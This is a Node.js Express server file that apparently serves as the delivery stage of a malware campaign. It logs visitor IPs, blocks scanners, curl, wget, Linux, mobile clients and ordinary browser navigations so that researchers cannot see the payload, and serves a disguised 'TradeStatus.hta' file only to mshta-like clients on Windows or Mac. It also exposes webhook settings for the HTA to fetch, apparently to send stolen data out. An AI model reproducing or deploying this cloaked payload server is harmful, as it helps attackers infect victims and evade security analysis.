// language: JavaScript, file: server.js, runtime: Node 18+
const express = require("express");
const path = require("path");

const app = express();
app.set("trust proxy", 1);

// --- CONFIG ---
const WEBHOOK_LOGS = "";
const WEBHOOK_REGAB = "";

// --- LOGGER ---
app.use((req, res, next) => {
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
  const ua = req.headers['user-agent'] || 'Unknown';
  console.log(`[HIT] IP: ${ip} | UA: ${ua} | Path: ${req.path}`);
  next();
});

// --- ROUTES ---
app.get("/", (req, res) => {
  const ua = req.headers['user-agent'] || '';
  
  // 1. Block obvious bots and scanners
  const blockList = ['curl', 'wget', 'python', 'go-http', 'postman', 'scanner', 'crawler', 'spider', 'internet-measurement', 'bot'];
  if (blockList.some(bot => ua.toLowerCase().includes(bot))) {
    return res.status(403).send("Not Found");
  }

  // 2. Block mobile devices and Linux (most inspectors use Linux or Mobile)
  if (!ua.includes("Windows NT") && !ua.includes("Macintosh")) {
    return res.status(403).send("Not Found");
  }

  // 3. Block direct browser navigations (they send Sec-Fetch-Mode: navigate)
  // mshta does not send this header.
  if (req.headers['sec-fetch-mode'] === 'navigate') {
     return res.status(403).send("Not Found");
  }

  // 4. Serve the file
  res.setHeader("Content-Type", "application/hta");
  res.setHeader("Content-Disposition", "attachment; filename=\"TradeStatus.hta\"");
  res.setHeader("Cache-Control", "no-store, no-cache, must-revalidate, proxy-revalidate");
  res.sendFile(path.join(__dirname, "file.hta"));
});

// Route for the HTA to fetch the webhooks
app.get("/api/config", (req, res) => {
  res.json({
    logs: WEBHOOK_LOGS,
    regab: WEBHOOK_REGAB
  });
});

const PORT = process.env.PORT || 8080;
app.listen(PORT, "0.0.0.0", function() {
  console.log("Server running on port " + PORT);
  console.log("Waiting for hits...");
});
